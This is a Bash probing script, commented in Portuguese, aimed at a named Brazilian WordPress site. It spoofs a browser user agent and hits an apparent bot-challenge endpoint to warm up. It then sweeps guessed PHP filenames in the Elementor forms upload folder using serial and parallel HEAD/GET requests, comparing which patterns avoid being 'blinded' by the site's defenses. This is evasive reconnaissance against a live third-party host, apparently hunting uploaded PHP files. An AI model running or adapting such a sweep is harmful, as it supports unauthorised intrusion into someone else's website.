#!/usr/bin/env bash
# probe12 - por que a varredura fica cega? Compara 6 padroes de request (20 draws cada) pos-warmup+calib.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT=/tmp/rvgp12; mkdir -p "$OUT"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/probe12.log"; }
codes(){ # le linhas "NNN url" do stdin, imprime "200=x 404=y 403=z 000=w"
  local a=0 b=0 c=0 d=0 ln code
  while IFS= read -r ln; do
    [[ "$ln" =~ ^[0-9]{3}\  ]] || continue
    code="${ln%% *}"
    case "$code" in 200) a=$((a+1));; 404) b=$((b+1));; 403) c=$((c+1));; 000) d=$((d+1));; esac
  done
  echo "200=$a 404=$b 403=$c 000=$d"
}
log "=== PROBE12 START ==="
# warmup ate page=200 (max 12)
for r in $(seq 1 12); do
  pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
  [[ "$pi" == "200" ]] && { log "warmup ok rodada $r"; break; }
  curl -s --max-time 15 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o /dev/null
  sleep 0.3
done
pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}index.php/")
pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}deadbeef0.php/")
log "calib: existe=$pi ausente=$pd"
# 20 URLs reais da ancora 6b181bf0 (embaralhadas) + 2 controles
awk 'BEGIN{for(i=0;i<20;i++) printf "%s6b181bf0%05x.php/\n", "'"$FORMS"'", i*37}' > "$OUT/u20.txt"
echo "${FORMS}index.php/" >> "$OUT/u20.txt"; echo "${FORMS}deadbeef0.php/" >> "$OUT/u20.txt"
log "--- A) SERIAL HEAD x20 (um curl por url) ---"
: > "$OUT/a.txt"
while IFS= read -r u; do
  c=$(curl -s -o /dev/null -w '%{http_code} %{url_effective}\n' --head --max-time 15 --connect-timeout 6 -A "$UA" "$u")
  echo "$c" >> "$OUT/a.txt"
done < "$OUT/u20.txt"
codes < "$OUT/a.txt" | tee -a "$OUT/probe12.log"
log "--- B) SERIAL GET x20 ---"
: > "$OUT/b.txt"
while IFS= read -r u; do
  c=$(curl -s -o /dev/null -w '%{http_code} %{url_effective}\n' --max-time 15 --connect-timeout 6 -A "$UA" "$u")
  echo "$c" >> "$OUT/b.txt"
done < "$OUT/u20.txt"
codes < "$OUT/b.txt" | tee -a "$OUT/probe12.log"
log "--- C) curl -Z P16 HEAD x20 (k.cfg, como sweep5b) ---"
: > "$OUT/k.cfg"; awk '{printf "url = \"%s\"\n", $0}' "$OUT/u20.txt" > "$OUT/k.cfg"
res=$(curl -s -Z --parallel-max 16 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
echo "$res" | codes | tee -a "$OUT/probe12.log"
log "--- D) curl -Z P4 HEAD x20 ---"
res=$(curl -s -Z --parallel-max 4 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
echo "$res" | codes | tee -a "$OUT/probe12.log"
log "--- E) curl -Z P16 GET x20 ---"
res=$(curl -s -Z --parallel-max 16 -K "$OUT/k.cfg" --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
echo "$res" | codes | tee -a "$OUT/probe12.log"
log "--- F) xargs -P4 HEAD x20 ---"
res=$(xargs -P4 -I{} curl -s -o /dev/null -w '%{http_code} {}\n' --head --max-time 15 --connect-timeout 6 -A "$UA" "{}" < "$OUT/u20.txt")
echo "$res" | codes | tee -a "$OUT/probe12.log"
log "--- G) SERIAL HEAD x20 DE NOVO (repete A: degradou ou é estavel?) ---"
: > "$OUT/g.txt"
while IFS= read -r u; do
  c=$(curl -s -o /dev/null -w '%{http_code} %{url_effective}\n' --head --max-time 15 --connect-timeout 6 -A "$UA" "$u")
  echo "$c" >> "$OUT/g.txt"
done < "$OUT/u20.txt"
codes < "$OUT/g.txt" | tee -a "$OUT/probe12.log"
log "=== PROBE12 END ==="